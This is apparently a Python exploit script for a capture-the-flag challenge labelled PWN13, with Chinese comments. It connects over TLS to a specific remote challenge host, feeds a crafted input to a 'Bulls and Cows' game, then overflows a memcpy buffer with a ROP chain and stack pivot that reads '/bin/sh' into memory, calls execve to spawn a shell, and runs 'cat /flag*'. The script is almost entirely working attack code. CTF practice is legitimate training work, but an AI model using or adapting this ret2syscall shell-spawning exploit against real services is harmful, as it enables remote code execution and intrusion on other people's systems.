#!/usr/bin/env python3
# PWN13 远程打靶 —— 宿主机直连（标准库），静态链接 memcpy 溢出 ret2syscall + 栈迁移
import socket, ssl, time, struct, sys

host = "2afsbz2rdddu6aer6axpl6tlzu.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

SUB_RSP_300_RET = 0x4009b9
POP_RAX_RET = 0x41f854
POP_RDI_RET = 0x401756
POP_RSI_RET = 0x401877
POP_RDX_RET = 0x442d06
SYSCALL_RET = 0x46f7b5
BSS = 0x6cc000

def p64(x): return struct.pack("<Q", x)

def build_payload():
    rop = b''
    rop += b'A' * 16
    rop += p64(POP_RAX_RET) + p64(0)
    rop += p64(POP_RDI_RET) + p64(0)
    rop += p64(POP_RSI_RET) + p64(BSS)
    rop += p64(POP_RDX_RET) + p64(8)
    rop += p64(SYSCALL_RET)
    rop += p64(POP_RAX_RET) + p64(59)
    rop += p64(POP_RDI_RET) + p64(BSS)
    rop += p64(POP_RSI_RET) + p64(0)
    rop += p64(POP_RDX_RET) + p64(0)
    rop += p64(SYSCALL_RET)
    payload = rop.ljust(768, b'B') + p64(0) + p64(SUB_RSP_300_RET)
    assert len(payload) == 784
    return payload

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)
s.settimeout(5)

def recvuntil(marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

recvuntil(b"Bulls and Cows: ")
s.sendall(b"0 0 -80\n")
recvuntil(b"You are very smart! input data: ")
s.sendall(build_payload() + b'/bin/sh\x00')   # 784 字节 payload + 8 字节 /bin/sh（ROP read 读入）
time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
sys.stdout.buffer.write(b"=== OUTPUT ===\n" + out + b"\n")
s.close()
